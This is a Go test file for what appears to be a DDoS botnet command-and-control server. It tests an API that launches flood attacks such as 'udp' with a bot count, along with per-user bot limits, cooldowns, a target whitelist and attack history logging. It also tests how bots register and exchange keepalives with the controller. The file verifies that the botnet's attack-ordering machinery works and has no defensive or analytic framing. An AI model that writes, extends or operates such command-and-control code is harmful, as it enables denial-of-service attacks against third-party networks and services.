package main

import (
	"bufio"
	"fmt"
	"io"
	"log"
	"net"
	"os"
	"testing"
	"time"

	"github.com/DATA-DOG/go-sqlmock"
)

func TestMain(m *testing.M) {
	log.SetOutput(io.Discard)
	os.Exit(m.Run())
}

func setupAPITestServer(t *testing.T) (*Server, sqlmock.Sqlmock, func()) {
	t.Helper()
	cfg := testConfig(t)
	db, mock, err := sqlmock.New(sqlmock.QueryMatcherOption(sqlmock.QueryMatcherEqual))
	if err != nil {
		t.Fatalf("sqlmock.New: %v", err)
	}
	srv := NewServer(cfg, newDatabase(db))
	cleanup := func() {
		srv.clients.Close()
		if err := mock.ExpectationsWereMet(); err != nil {
			t.Errorf("unmet SQL expectations: %v", err)
		}
		_ = db.Close()
	}
	return srv, mock, cleanup
}

func TestAPIHappyPathLaunchesAttack(t *testing.T) {
	srv, mock, cleanup := setupAPITestServer(t)
	defer cleanup()

	mock.ExpectQuery(sqlSelectAPIKey).WithArgs("key-1").
		WillReturnRows(sqlmock.NewRows([]string{"username", "max_bots", "admin"}).AddRow("alice", 10, 0))
	mock.ExpectQuery(sqlSelectWhitelist).
		WillReturnRows(sqlmock.NewRows([]string{"prefix", "netmask"}))
	mock.ExpectBegin()
	mock.ExpectQuery(sqlSelectUserLimits).WithArgs("alice").
		WillReturnRows(sqlmock.NewRows([]string{"id", "duration_limit", "cooldown"}).AddRow(1, 0, 0))
	// The API passes allowConcurrent=1, so no history/cooldown query is made.
	mock.ExpectExec(sqlInsertHistory).
		WithArgs(int64(1), int64(5), "udp 127.0.0.1 5 len=64 rand=1", int64(10)).
		WillReturnResult(sqlmock.NewResult(1, 1))
	mock.ExpectCommit()

	serverConn, clientConn := net.Pipe()
	done := make(chan struct{})
	go func() {
		defer close(done)
		srv.handleAPIConn(serverConn)
	}()
	defer clientConn.Close()

	_ = clientConn.SetDeadline(time.Now().Add(5 * time.Second))
	if _, err := io.WriteString(clientConn, "key-1|udp 127.0.0.1 5 len=64 rand=1\r\n"); err != nil {
		t.Fatalf("write API request: %v", err)
	}
	reply, err := bufio.NewReader(clientConn).ReadString('\n')
	if err != nil {
		t.Fatalf("read API reply: %v", err)
	}
	if reply != "OK\r\n" {
		t.Fatalf("API reply = %q, want OK", reply)
	}
	_ = clientConn.Close()
	select {
	case <-done:
	case <-time.After(3 * time.Second):
		t.Fatal("API handler did not exit after client closed")
	}
}

func TestAPIWhitelistErrorDeniesAttack(t *testing.T) {
	srv, mock, cleanup := setupAPITestServer(t)
	defer cleanup()

	mock.ExpectQuery(sqlSelectAPIKey).WithArgs("key-1").
		WillReturnRows(sqlmock.NewRows([]string{"username", "max_bots", "admin"}).AddRow("alice", 10, 0))
	mock.ExpectQuery(sqlSelectWhitelist).WillReturnError(fmt.Errorf("db down"))

	serverConn, clientConn := net.Pipe()
	done := make(chan struct{})
	go func() {
		defer close(done)
		srv.handleAPIConn(serverConn)
	}()
	defer clientConn.Close()

	_ = clientConn.SetDeadline(time.Now().Add(5 * time.Second))
	if _, err := io.WriteString(clientConn, "key-1|udp 127.0.0.1 5 len=64\r\n"); err != nil {
		t.Fatalf("write API request: %v", err)
	}
	reply, err := bufio.NewReader(clientConn).ReadString('\n')
	if err != nil {
		t.Fatalf("read API reply: %v", err)
	}
	if reply != "ERR|Whitelist check failed\r\n" {
		t.Fatalf("API reply = %q, want whitelist failure", reply)
	}
	_ = clientConn.Close()
	<-done
}

func TestAPIRejectsMalformedRequestsWithoutPanicking(t *testing.T) {
	srv, mock, cleanup := setupAPITestServer(t)
	defer cleanup()

	cases := []struct {
		request string
		want    string
		query   bool
	}{
		{"no-separator-here\r\n", "ERR|API code invalid\r\n", false},
		{"key-1|\r\n", "ERR|API code invalid\r\n", false},
		{"key-1|-10 udp 127.0.0.1 5\r\n", "ERR|Specified bot count over limit\r\n", true},
		{"key-1|-6 udp 127.0.0.1 5\r\n", "ERR|Specified bot count over limit\r\n", true},
		{"key-1|-5\r\n", "ERR|Failed parsing botcount\r\n", true},
		{"key-1|udp 127.0.0.1 301\r\n", "ERR|Failed parsing attack command\r\n", true},
		{"key-1|udp 127.0.0.1 5 source=127.0.0.2\r\n", "ERR|Failed parsing attack command\r\n", true},
	}
	for _, tc := range cases {
		if tc.query {
			mock.ExpectQuery(sqlSelectAPIKey).WithArgs("key-1").
				WillReturnRows(sqlmock.NewRows([]string{"username", "max_bots", "admin"}).AddRow("alice", 5, 0))
		}
		serverConn, clientConn := net.Pipe()
		done := make(chan struct{})
		go func() {
			defer close(done)
			srv.handleAPIConn(serverConn)
		}()
		_ = clientConn.SetDeadline(time.Now().Add(5 * time.Second))
		if _, err := io.WriteString(clientConn, tc.request); err != nil {
			t.Fatalf("%q: write: %v", tc.request, err)
		}
		reply, err := bufio.NewReader(clientConn).ReadString('\n')
		if err != nil {
			t.Fatalf("%q: read: %v", tc.request, err)
		}
		if reply != tc.want {
			t.Errorf("%q: reply = %q, want %q", tc.request, reply, tc.want)
		}
		_ = clientConn.Close()
		select {
		case <-done:
		case <-time.After(3 * time.Second):
			t.Fatalf("%q: handler did not exit", tc.request)
		}
	}

	serverConn, clientConn := net.Pipe()
	done := make(chan struct{})
	go func() {
		defer close(done)
		srv.handleAPIConn(serverConn)
	}()
	_ = clientConn.SetDeadline(time.Now().Add(5 * time.Second))
	// An empty API key must be rejected before any database lookup.
	if _, err := io.WriteString(clientConn, "|udp 127.0.0.1 5\r\n"); err != nil {
		t.Fatalf("write: %v", err)
	}
	reply, err := bufio.NewReader(clientConn).ReadString('\n')
	if err != nil || reply != "ERR|API code invalid\r\n" {
		t.Errorf("empty key reply = %q, err=%v", reply, err)
	}
	_ = clientConn.Close()
	<-done
}

func waitForCondition(t *testing.T, timeout time.Duration, desc string, cond func() bool) {
	t.Helper()
	deadline := time.Now().Add(timeout)
	for time.Now().Before(deadline) {
		if cond() {
			return
		}
		time.Sleep(10 * time.Millisecond)
	}
	t.Fatalf("timed out waiting for %s", desc)
}

func TestBotRegistrationHelloAndEchoProtocol(t *testing.T) {
	srv := NewServer(testConfig(t), nil)
	defer srv.clients.Close()

	serverConn, clientConn := net.Pipe()
	done := make(chan struct{})
	go func() {
		defer close(done)
		srv.handleCNCConn(serverConn)
	}()
	defer clientConn.Close()

	_ = clientConn.SetDeadline(time.Now().Add(5 * time.Second))
	// 0x00000002 + sourceLen=6 + "x86_64"
	hello := []byte{0x00, 0x00, 0x00, 0x02, 0x06, 'x', '8', '6', '_', '6', '4'}
	if _, err := clientConn.Write(hello); err != nil {
		t.Fatalf("write hello: %v", err)
	}
	waitForCondition(t, 2*time.Second, "bot to register", func() bool { return srv.clients.Count() == 1 })
	dist := srv.clients.Distribution()
	if dist["x86_64"] != 1 {
		t.Errorf("bot source distribution = %v, want one x86_64", dist)
	}

	keepalive := []byte{0xAB, 0xCD}
	if _, err := clientConn.Write(keepalive); err != nil {
		t.Fatalf("write keepalive: %v", err)
	}
	echo := make([]byte, 2)
	if _, err := io.ReadFull(clientConn, echo); err != nil {
		t.Fatalf("read echo: %v", err)
	}
	if echo[0] != 0xAB || echo[1] != 0xCD {
		t.Fatalf("echo = %x, want abcd", echo)
	}

	_ = clientConn.Close()
	select {
	case <-done:
	case <-time.After(3 * time.Second):
		t.Fatal("bot handler did not exit after disconnect")
	}
	waitForCondition(t, 2*time.Second, "bot removal", func() bool { return srv.clients.Count() == 0 })
}
